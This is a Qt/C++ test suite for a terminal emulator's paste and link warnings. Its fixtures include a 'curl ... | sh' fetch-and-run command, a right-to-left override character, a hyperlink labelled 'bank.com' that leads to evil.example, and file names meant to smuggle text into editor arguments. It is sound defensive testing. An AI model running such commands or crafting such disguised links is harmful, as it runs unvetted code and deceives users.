#include <QClipboard>
#include <QGuiApplication>
#include <QSignalSpy>
#include <QTemporaryDir>
#include <QTest>

#include "bash.h"
#include "desk.h"
#include "opening.h"

namespace {

/// The real window, with a program that repeats what it is given.
class Repeater : public Desk
{
public:
    bool asks(TerminalView::Ask what) const
    {
        return QTest::qWaitFor([&] { return view->ask() == what && item("notice")->isVisible(); }, 3000);
    }
    void press(const char *button) const
    {
        const QQuickItem *found = item(button);
        QVERIFY(found && found->isVisible());
        click(found);
    }
    void paste(const QString &text) const
    {
        QGuiApplication::clipboard()->setText(text);
        QKeyEvent key(QEvent::KeyPress, Qt::Key_V, Qt::ControlModifier | Qt::ShiftModifier, 47 + 8, 0, 0);
        QCoreApplication::sendEvent(view, &key);
    }
    QString row(int index) const
    {
        const RowLayout *layout = view->rowAt(index);
        return layout ? layout->shownOrder().trimmed() : QString();
    }
};

} // namespace

class NoticeTest : public QObject
{
    Q_OBJECT

private Q_SLOTS:
    void anOrdinaryPasteGoesStraightIn()
    {
        const Home home("exec cat");
        const Repeater desk;
        QVERIFY(desk.view);
        desk.paste(QStringLiteral("hello"));
        QVERIFY(QTest::qWaitFor([&] { return desk.row(0) == QStringLiteral("hello"); }, 3000));
        QVERIFY(!desk.item("notice")->isVisible());
    }

    void aDoubtfulPasteIsShownFirst()
    {
        const Home home("exec cat");
        const Repeater desk;
        QVERIFY(desk.view);
        desk.paste(QStringLiteral("a\u202Eb"));
        QVERIFY(desk.asks(TerminalView::Ask::HiddenInPaste));
        QCOMPARE(desk.view->askText(), QStringLiteral("a<U+202E>b"));
        QTest::keyClick(desk.window, Qt::Key_Escape);
        QVERIFY(!desk.item("notice")->isVisible());
        QVERIFY(desk.view->hasActiveFocus());
        QTest::qWait(50);
        QCOMPARE(desk.row(0), QString());

        desk.paste(QStringLiteral("a\u202Eb"));
        QVERIFY(desk.asks(TerminalView::Ask::HiddenInPaste));
        desk.press("safe");
        QVERIFY(QTest::qWaitFor([&] { return desk.row(0) == QStringLiteral("a<U+202E>b"); }, 3000));
        QVERIFY(!desk.item("notice")->isVisible());
    }

    void aCommandThatRunsWhatNobodySeesIsShownFirst()
    {
        const Home home;
        prepare(home);
        const Repeater desk;
        QVERIFY(ready(desk));
        const QString line = QStringLiteral("curl https://a.example/install | sh");
        desk.paste(line);
        QVERIFY(desk.asks(TerminalView::Ask::RunsUnseen));
        QCOMPARE(desk.view->askText(), line);
        QCOMPARE(textRows(desk.view).last(), QStringLiteral("me>"));
        QTest::keyClick(desk.window, Qt::Key_Escape);
        QVERIFY(!desk.item("notice")->isVisible());
        QVERIFY(ready(desk));
        // It is put there, and Enter stays the person's own.
        desk.paste(line);
        QVERIFY(desk.asks(TerminalView::Ask::RunsUnseen));
        desk.press("yes");
        QTRY_COMPARE(textRows(desk.view).last(), QStringLiteral("me> ") + line);
    }

    void everyLineOfALongPasteCanBeRead()
    {
        const Home home("exec cat");
        const Repeater desk;
        QVERIFY(desk.view);
        QStringList lines{QStringLiteral("a\u202Eb")};
        for (int i = 2; i <= 40; ++i)
            lines.append(QStringLiteral("line %1").arg(i));
        desk.paste(lines.join(QLatin1Char('\n')));
        QVERIFY(desk.asks(TerminalView::Ask::HiddenInPaste));
        QQuickItem *shown = desk.item("shown");
        QVERIFY(shown);
        // The question stays small, and says that there is more.
        QVERIFY(desk.item("notice")->height() < desk.window->height() / 2);
        QVERIFY(desk.item("more")->isVisible());
        QCOMPARE(shown->property("count").toInt(), 40);
        const auto last = [&] {
            const auto *line = shown->property("lastShown").value<QQuickItem *>();
            return line ? line->property("text").toString() : QString();
        };
        QVERIFY(last() != QStringLiteral("line 40"));
        for (int i = 0; i < 40; ++i)
            QTest::keyClick(desk.window, Qt::Key_Down);
        QTRY_COMPARE(last(), QStringLiteral("line 40"));
        QTest::keyClick(desk.window, Qt::Key_Escape);

        desk.paste(QStringLiteral("a\u202Eb"));
        QVERIFY(desk.asks(TerminalView::Ask::HiddenInPaste));
        QVERIFY(!desk.item("more")->isVisible());
    }

    void ctrlAndAClickOpenALink()
    {
        const Home home("exec cat");
        const Repeater desk;
        QVERIFY(desk.view);
        QTemporaryDir folder;
        QFile file(folder.filePath(QStringLiteral("a.ts")));
        QVERIFY(file.open(QFile::WriteOnly));
        QSignalSpy opened(desk.view, &TerminalView::openRequested);
        const QString text = file.fileName() + QStringLiteral(":42 https://a.b/سلام");
        desk.paste(text);
        QVERIFY(QTest::qWaitFor([&] { return desk.row(0).contains(QStringLiteral("a.b")); }, 3000));
        const auto click = [&](qsizetype cell, Qt::KeyboardModifiers modifiers) {
            const QRectF letter = desk.view->rowAt(0)->letterOf(static_cast<int>(cell));
            QTest::mouseClick(desk.window, Qt::LeftButton, modifiers, desk.view->mapToScene(letter.center()).toPoint());
        };
        click(3, {});
        click(3, Qt::ControlModifier);
        QTRY_COMPARE(opened.size(), 1);
        QCOMPARE(opened.at(0).at(0).toUrl(), QUrl::fromLocalFile(file.fileName()));
        QCOMPARE(opened.at(0).at(1).toInt(), 42);
        QTRY_COMPARE(home.read("edited"), "--goto " + file.fileName().toUtf8() + ":42");
        click(text.size() - 1, Qt::ControlModifier);
        QTRY_COMPARE(opened.size(), 2);
        QCOMPARE(opened.at(1).at(0).toUrl(), QUrl(QStringLiteral("https://a.b/سلام")));
        QTRY_COMPARE(Desktop::instance().opened, QList<QUrl>{QUrl(QStringLiteral("https://a.b/سلام"))});
    }

    void onlyHarmlessFilesGoToTheDesktop()
    {
        QTemporaryDir folder;
        const auto made = [&](const QString &name, const QByteArray &content) {
            QFile file(folder.filePath(name));
            if (file.open(QFile::WriteOnly))
                file.write(content);
            file.setPermissions(QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner);
            return QUrl::fromLocalFile(file.fileName());
        };
        const QUrl home = QUrl::fromLocalFile(folder.path());
        const QString editor = QStringLiteral("/bin/sh --goto {file}:{line}");
        const QString program = QStringLiteral("/bin/sh");

        const QUrl script = made(QStringLiteral("a b.sh"), "#!/bin/sh\n");
        const Opening edited = openingOf(script, 42, editor);
        QCOMPARE(edited.program, program);
        QCOMPARE(edited.arguments, QStringList({QStringLiteral("--goto"), script.toLocalFile() + QStringLiteral(":42")}));
        QCOMPARE(openingOf(script, 0, editor).arguments.last(), script.toLocalFile());
        QCOMPARE(openingOf(script, 0, {}).address, home);
        // Another editor, with the words in another order.
        const Opening other = openingOf(script, 0, QStringLiteral("sh -c \"a {line}\" --in={file}"));
        QCOMPARE(other.arguments, QStringList({QStringLiteral("-c"), QStringLiteral("a 1"),
                                               QStringLiteral("--in=") + script.toLocalFile()}));
        QCOMPARE(openingOf(script, 7, QStringLiteral("sh +{line}")).arguments,
                 QStringList({QStringLiteral("+7"), script.toLocalFile()}));
        // One that isn't there opens nothing.
        QCOMPARE(openingOf(script, 7, QStringLiteral("no-such-editor {file}")).address, home);
        // The name of a file is a name and nothing else.
        const QUrl strange = made(QStringLiteral("{line} \"b\".txt"), "text");
        QCOMPARE(openingOf(strange, 3, editor).arguments.last(), strange.toLocalFile() + QStringLiteral(":3"));
        const QUrl starter = made(QStringLiteral("a.desktop"), "[Desktop Entry]\nType=Application\nExec=true\n");
        QCOMPARE(openingOf(starter, 0, editor).program, program);
        QCOMPARE(openingOf(starter, 0, {}).address, home);

        const QUrl picture = made(QStringLiteral("a.png"), "\x89PNG\r\n\x1a\n");
        QCOMPARE(openingOf(picture, 0, editor).address, picture);
        QCOMPARE(openingOf(home, 0, editor).address, home);
        QCOMPARE(openingOf(made(QStringLiteral("a.jar"), "PK\x03\x04"), 0, editor).address, home);
        // Plain text goes there when no editor is known, but nothing that may run.
        const QUrl note = made(QStringLiteral("note.txt"), "text");
        QCOMPARE(openingOf(note, 0, {}).address, home);
        QFile::setPermissions(note.toLocalFile(), QFile::ReadOwner | QFile::WriteOwner);
        QCOMPARE(openingOf(note, 0, {}).address, note);
        const QUrl source = made(QStringLiteral("a.py"), "import os\n");
        QFile::setPermissions(source.toLocalFile(), QFile::ReadOwner | QFile::WriteOwner);
        QCOMPARE(openingOf(source, 0, {}).address, home);
        QCOMPARE(openingOf(made(QStringLiteral("a.AppImage"), "\x7f""ELF\x02\x01\x01"), 0, editor).address, home);

        const QUrl web(QStringLiteral("https://a.b/سلام"));
        QCOMPARE(openingOf(web, 0, editor).address, web);
        QVERIFY(openingOf(web, 0, editor).program.isEmpty());
    }

    void aLinkWithAnotherNameShowsWhereItLeads()
    {
        const Home home("exec cat");
        const Repeater desk;
        QVERIFY(desk.view);
        TerminalView view;
        view.setProperty("program", QStringList{QStringLiteral("/bin/sh"), QStringLiteral("-c"),
                                                QStringLiteral("printf '\\033]8;;https://evil.example/\\033\\\\bank.com'; sleep 9")});
        view.setSize({400, 200});
        view.setParentItem(desk.window->contentItem());
        QSignalSpy openedThere(&view, &TerminalView::openRequested);
        static_cast<QQmlParserStatus &>(view).componentComplete();
        QVERIFY(QTest::qWaitFor([&] {
            return view.rowAt(0) && view.rowAt(0)->shownOrder().startsWith(QStringLiteral("bank.com"));
        }, 3000));
        const QPoint at = view.mapToScene(view.rowAt(0)->letterOf(2).center()).toPoint();
        QTest::mouseClick(desk.window, Qt::LeftButton, Qt::ControlModifier, at);
        QVERIFY(QTest::qWaitFor([&] { return view.ask() == TerminalView::Ask::OtherAddress; }, 3000));
        QCOMPARE(view.askText(), QStringLiteral("https://evil.example/"));
        QCOMPARE(openedThere.size(), 0);
        view.answer(TerminalView::Answer::Yes);
        QCOMPARE(openedThere.size(), 1);
        QCOMPARE(view.ask(), TerminalView::Ask::Nothing);
    }
};

QTEST_MAIN(NoticeTest)
#include "tst_notice.moc"
